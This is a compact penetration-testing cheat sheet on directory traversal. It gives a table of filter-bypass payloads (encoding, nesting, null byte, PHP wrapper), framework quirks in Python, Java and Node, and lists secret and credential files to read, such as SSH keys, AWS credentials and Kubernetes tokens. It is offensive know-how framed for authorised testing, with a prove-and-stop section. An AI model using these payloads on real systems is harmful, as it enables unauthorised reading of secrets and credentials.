# Directory traversal: reading files and encoding bypasses

Distilled from notes 01, 04, 08, 12. Paraphrased. Match the bypass to WHERE the filter sits.

## Confirm the read
Unix: `../../../../etc/passwd` -> `root:x:0:0:` confirms. Windows: `..\..\..\windows\win.ini` (both `../` and `..\` valid). First pass, also try `....//....//....//etc/passwd` and `%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd` so one request covers the common filters.

## The bypass ladder (PortSwigger 6 labs + extras)
| Obstacle | Bypass | Payload |
|---|---|---|
| no defense | plain | `../../../etc/passwd` |
| `../` stripped/blocked | absolute path | `/etc/passwd`, `C:\windows\win.ini` |
| non-recursive strip (one pass) | nested | `....//`, `....\/`, `..././`, `.../.../` |
| strip before passing to app (URL path / multipart filename) | URL-encode | `%2e%2e%2f`, `..%2f`, `%2e%2e%5c` |
| WAF decodes once then regex | double-encode | `%252e%252e%252f` |
| slash/char filter (IIS/old) | UTF-8 overlong | `..%c0%af`, `..%c1%9c`, `..%ef%bc%8f`, `%c0%ae%c0%ae/` |
| must start with base folder | prepend base | `/var/www/images/../../../etc/passwd` |
| must end with `.png` | null byte | `../../../etc/passwd%00.png` |
| appends `.php`/suffix | path truncation | `../../etc/passwd/././.` (x~4096) |
| filters the word `passwd` | wrapper | `php://filter/convert.base64-encode/resource=/etc/passwd` |
| router collapses raw `/` | encode slashes | `..%2f..%2f..%2fetc%2fpasswd` (Grafana) |

Double-encoding is the go-to WAF bypass: the WAF decodes `%252e` -> `%2e` and its regex doesn't match `../`; the app decodes a second time on use and the traversal resolves.

## Language / framework quirks
- **Python `os.path.join(base, user)`**: an ABSOLUTE `user` discards `base` (`os.path.join(cwd,"public","/etc/passwd")` = `/etc/passwd`). So `/etc/passwd` beats a "join to safe base" defense.
- **Java**: requesting a DIRECTORY returns a directory LISTING (recon aid); `getCanonicalPath` is the fix.
- **Node/Bun path desync**: the URL parser keeps `//` but `path.join()` collapses it -> `//admin/secret` bypasses a `startsWith("/admin")` string check. Test `//`, `\`, `%2f`, `%5c` on path-normalizing params.

## Interesting files (prove impact, minimal)
- Linux marker: `/etc/passwd`, `/etc/hosts`. Impact: `.env`, `wp-config.php`, `config.php`, `settings.py`, `application.properties`, `database.yml`, `secrets.yml`/`secret_key_base`, `/proc/self/environ` (env secrets, AWS keys, JWT secrets), `~/.ssh/id_rsa`, `~/.bash_history`, `.git/config`.
- Windows marker: `C:\windows\win.ini`. Impact: `web.config`, `C:\inetpub\...`, `C:\xampp\apache\logs\access.log`, `Unattend.xml`, `NTUSER.DAT`.
- Cloud/container: `/proc/self/environ`, `~/.aws/credentials`, `/var/run/secrets/kubernetes.io/serviceaccount/token`, `grafana.db`.

## Prove-and-stop
One marker file to confirm you left the base dir, then ONE app-secret read (redact its value in the report). Don't read `/etc/shadow`/private keys beyond proving the path; don't exfiltrate user data.
